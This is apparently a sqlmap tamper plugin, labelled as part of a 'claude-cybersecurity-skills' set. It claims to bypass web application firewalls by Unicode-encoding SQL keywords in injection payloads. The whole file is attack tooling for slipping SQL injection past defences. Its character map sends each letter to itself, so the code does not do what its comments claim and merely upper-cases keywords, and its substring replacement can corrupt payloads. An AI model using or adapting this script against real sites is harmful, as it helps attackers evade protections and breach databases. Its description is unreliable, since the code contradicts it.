#!/usr/bin/env python
# claude-cybersecurity-skills sqlmap tamper: unicode encoding of keywords
# Bypasses pattern-matching WAFs that don't normalize Unicode
# Usage: sqlmap -u URL --tamper=ccs_unicode_encode

from lib.core.enums import PRIORITY

__priority__ = PRIORITY.NORMAL

UNICODE_MAP = {
    'S': 'S', 'E': 'E', 'L': 'L', 'C': 'C', 'T': 'T',
    'U': 'U', 'N': 'N', 'I': 'I', 'O': 'O', 'F': 'F',
    'R': 'R', 'M': 'M', 'W': 'W', 'H': 'H', 'A': 'A',
    'D': 'D', 'B': 'B', 'Y': 'Y',
}

KEYWORDS = ("SELECT", "UNION", "FROM", "WHERE", "AND", "OR", "ORDER", "BY",
            "GROUP", "HAVING", "INSERT", "UPDATE", "DELETE", "LIMIT")


def dependencies():
    pass


def tamper(payload, **kwargs):
    """
    Replaces SQL keywords with their Unicode-escape-sequence equivalents.
    Many WAFs decode Unicode before matching but some don't.
    """
    if payload:
        for kw in KEYWORDS:
            # Lower-case
            if kw.lower() in payload:
                encoded = ''.join(UNICODE_MAP.get(c, c) for c in kw)
                payload = payload.replace(kw.lower(), encoded)
            # Upper-case
            if kw in payload:
                encoded = ''.join(UNICODE_MAP.get(c, c) for c in kw)
                payload = payload.replace(kw, encoded)

    return payload
